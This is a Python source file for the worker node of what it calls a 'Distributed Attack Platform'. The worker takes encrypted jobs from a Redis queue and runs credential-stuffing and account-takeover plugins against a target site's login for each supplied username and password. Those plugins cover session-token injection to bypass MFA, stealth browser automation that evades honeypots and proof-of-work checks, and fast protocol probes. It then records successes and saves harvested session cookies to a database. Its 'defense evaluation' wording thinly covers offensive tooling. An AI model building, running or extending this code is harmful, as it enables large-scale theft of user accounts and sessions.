import asyncio
import os
import sys
import socket
import json
import time
from urllib.parse import urlparse

# --- 1. INDUSTRIAL COMPATIBILITY PATCH (For Python 3.14) ---
import builtins
try:
    import cmdop.exceptions
    if not hasattr(cmdop.exceptions, 'TimeoutError'):
        cmdop.exceptions.TimeoutError = builtins.TimeoutError
except ImportError:
    pass

# --- 2. INDUSTRIAL PATH FIX ---
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
if BASE_DIR not in sys.path:
    sys.path.append(BASE_DIR)

from core.agent_host import AgentHost
from utils.queue_mgr import QueueManager
from utils.telemetry import TelemetryManager
from utils.security import CryptoManager

async def send_heartbeat(qm, agent_id):
    """Maintains fleet visibility in the Dashboard."""
    while True:
        try:
            heartbeat_key = f"heartbeat:{agent_id}"
            qm.r.set(heartbeat_key, time.time(), ex=30)
        except:
            pass
        await asyncio.sleep(10)

async def agent_worker_loop():
    print("="*60)
    print("   DISTRIBUTED ATTACK PLATFORM - INTELLIGENT AGENT v7.0")
    print("="*60)

    try:
        r_host = os.getenv("REDIS_HOST", "localhost")
        p_host = os.getenv("DB_HOST", "localhost")

        host = AgentHost()
        host.load_plugins() 
        
        qm = QueueManager(host=r_host) 
        tm = TelemetryManager(host=p_host) 
        cm = CryptoManager() 
        
        agent_id = socket.gethostname()
        
        print(f"[*] Identity: {agent_id}")
        print(f"[*] Mode: ADAPTIVE DEFENSE EVALUATION")
        print(f"[*] Status: ONLINE")
        print("-" * 60)
        print("[*] LISTENING FOR ENCRYPTED OBJECTIVES...")

        asyncio.create_task(send_heartbeat(qm, agent_id))

    except Exception as e:
        print(f"[-] Initialization Error: {e}")
        return

    while True:
        raw_data = qm.r.blpop(qm.queue_name, timeout=5)
        
        if raw_data:
            try:
                # Decrypt the objective
                task = json.loads(cm.decrypt_data(raw_data[1]))
                sequence = task['sequence']
                config = task['config']
                target_url = config.get('target_url')

                print(f"\n[!] OBJECTIVE RECEIVED: Evaluate Defenses on {target_url}")
                print(f"[*] Strategy: Autonomous Sequence over {len(task['credentials'])} accounts.")

                for user, pwd in task['credentials']:
                    print(f"\n" + "-"*40)
                    print(f"[*] TARGET SUBJECT: {user}")
                    is_compromised = False
                    
                    for plugin_name in sequence:
                        if is_compromised: 
                            break 
                        
                        if plugin_name not in host.plugins:
                            continue

                        # --- LIVE DEFENSE ANALYSIS LOGGING ---
                        print(f"\n[?] ANALYZING DEFENSE SIGNATURE...")
                        static_fields = config['fields'].get('static_fields', {})
                        if static_fields:
                            print(f"    - Found {len(static_fields)} security tokens (CSRF/State).")
                        
                        # Explain the specific Strategy being used
                        if plugin_name == 'session_hijacker':
                            print(f"[*] STRATEGY: Attempting MFA Bypass via Token Injection...")
                            p_data = [s for s in task['sessions'] if s.get('user_email') == user]
                            if not p_data: 
                                print(f"    - No tokens in SQL Vault for {user}. Skipping module.")
                                continue
                        elif plugin_name == 'stealth_browser':
                            print(f"[*] STRATEGY: Human Emulation (Playwright Stealth)...")
                            print(f"    - Bypassing Honeypots & Solving PoW Challenges.")
                            p_data = [[user, pwd]]
                        else:
                            print(f"[*] STRATEGY: High-Velocity Protocol Probe...")
                            p_data = [[user, pwd]]

                        # Execute the plugin
                        results = await host.execute_task(plugin_name, config, p_data)
                        
                        if results:
                            for r in results:
                                # Report to Postgres
                                tm.report_result(
                                    agent_id, target_url, user, pwd,
                                    r.get('status', 0), r.get('time', 0.0), r.get('result', 'FAIL')
                                )
                                
                                # Evaluate the Result
                                result_status = str(r.get('result')).upper()
                                if "SUCCESS" in result_status:
                                    print(f"\n[!] BYPASS VERIFIED: {plugin_name} neutralized the defense.")
                                    is_compromised = True
                                    
                                    # Automated Session Harvesting
                                    if r.get('harvested_cookies'):
                                        domain = urlparse(target_url).netloc
                                        tm.save_harvested_session(agent_id, domain, user, r.get('harvested_cookies'))
                                    break
                                elif "BLOCKED" in result_status or r.get('status') == 403:
                                    print(f"    [!] DEFENSE ACTIVE: Request blocked by WAF/Firewall.")
                                elif r.get('status') == 429:
                                    print(f"    [!] DEFENSE ACTIVE: Rate Limiter triggered.")
                                else:
                                    print(f"    [-] DEFENSE HELD: {plugin_name} rejected (Invalid Credentials).")
                    
                    if not is_compromised:
                        print(f"\n[X] RESULT: All attack vectors exhausted for {user}.")

                print("\n" + "="*60 + "\n[*] MISSION COMPLETE. STANDING BY...")

            except Exception as e:
                print(f"[!] Processing Error: {e}")
        else:
            await asyncio.sleep(1)

if __name__ == "__main__":
    try:
        asyncio.run(agent_worker_loop())
    except KeyboardInterrupt:
        print("\n[!] Agent Node offline.")